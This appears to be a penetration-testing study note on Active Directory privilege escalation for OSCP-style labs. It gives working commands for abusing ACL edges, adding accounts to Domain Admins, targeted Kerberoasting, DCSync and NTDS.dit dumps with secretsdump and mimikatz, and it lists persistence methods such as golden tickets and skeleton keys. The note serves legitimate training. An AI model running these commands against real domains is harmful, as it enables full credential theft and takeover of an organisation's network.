---
tags: [ad]
---
# AD PrivEsc & Domain Dominance

> Escalating from a foothold account to Domain Admin via ACL abuse, then owning the DC (DCSync / NTDS dump) for
> total control.
> Related: [[AD MOC]] · [[AD Enumeration]] · [[Kerberos Attacks]] · [[Credential Access and Movement]]

## ACL / ACE abuse (the BloodHound edges)
BloodHound shows *permissions one object has over another* as edges. Each is a concrete escalation:

| Edge | What it means | Abuse |
|---|---|---|
| **GenericAll** | full control over the object | reset a user's password; add self to a group; RBCD on a computer |
| **GenericWrite / WriteProperty** | write attributes | set SPN (→ targeted Kerberoast); set logon script; RBCD |
| **WriteDACL** | modify the object's ACL | grant yourself GenericAll, then abuse it |
| **WriteOwner** | become owner | take ownership → grant rights → abuse |
| **ForceChangePassword** | reset password w/o knowing old | set a new password, log in as them |
| **AddMember** | add members to a group | add yourself to a privileged group |
| **AllowedToDelegate / RBCD** | delegation | S4U impersonate admin → [[Kerberos Attacks]] |

Tooling to execute these edges:
```bash
# Reset a password you have ForceChangePassword/GenericAll over:
net rpc password "victim" "NewPass123!" -U "corp.htb/you%pass" -S <dc>
bloodyAD -d corp.htb -u you -p pass --host <dc> set password victim 'NewPass123!'
# Add yourself to a group (AddMember/GenericAll on group):
net rpc group addmem "Domain Admins" you -U "corp.htb/you%pass" -S <dc>
# Targeted Kerberoast (GenericWrite → set SPN → roast → reset):
targetedKerberoast.py -d corp.htb -u you -p pass
# RBCD (GenericWrite on a computer):
impacket-addcomputer / rbcd.py ... ; then getST -impersonate Administrator
```
PowerView on Windows: `Set-DomainUserPassword`, `Add-DomainGroupMember`, `Add-DomainObjectAcl`.

## DCSync — dump the domain from any DCSync-capable account
Accounts with **Replicating Directory Changes** rights (Domain Admins, some delegated accounts — BloodHound's
"DCSync" query) can ask the DC to replicate secrets, yielding **every user's hash including krbtgt**, without
touching the DC's disk:
```bash
impacket-secretsdump corp.htb/user:pass@<dc>                    # dumps NTDS via DRSUAPI
impacket-secretsdump -just-dc corp.htb/user:pass@<dc>
# mimikatz: lsadump::dcsync /domain:corp.htb /user:krbtgt
```
Getting the **krbtgt** hash → **golden tickets** = permanent domain control. → [[Kerberos Attacks]]

## Dumping NTDS.dit directly (on the DC)
If you have admin on the DC:
```bash
# Volume shadow copy → grab ntds.dit + SYSTEM, secretsdump offline:
impacket-secretsdump -ntds ntds.dit -system SYSTEM LOCAL
# Or remotely with admin creds:
impacket-secretsdump -just-dc-ntlm corp.htb/admin:pass@<dc>
```
This is every credential in the domain → crack or pass any of them.

## Common full chains (recognise the pattern)
```
Web/service foothold → dump host creds → PtH to a 2nd host where a DA is logged in →
LSASS dump → DA credential → DCSync → own domain.

or:  AS-REP/Kerberoast → crack service acct → it has GenericAll on a group → add self →
that group is admin on the DC → secretsdump → done.
```
BloodHound turns "which chain?" into a query. → [[AD Enumeration]]

## Domain persistence (know it exists; use sparingly on OSCP)
- **Golden ticket** (krbtgt) / **Silver ticket** (service hash). → [[Kerberos Attacks]]
- **DCSync-rights grant** to a controlled account, **AdminSDHolder** abuse, **skeleton key**.

## Proof for the report
On each host and the DC: `whoami` / `hostname` / `ipconfig` in the same screenshot as `proof.txt`. For the AD
set you typically need to demonstrate compromise of the whole chain. → [[Note-Taking and Reporting]]

## Pitfalls  #rabbit-hole
- Trying random privesc instead of reading BloodHound's exact edge and abusing *that*.
- DCSync needs the replication right — confirm via BloodHound before assuming.
- Changing a production account's password (ForceChangePassword) may break the box's intended state — note the
  original where possible, and it can disrupt other users' access.
- Clock skew on Kerberos-based steps. → [[Kerberos Attacks]]
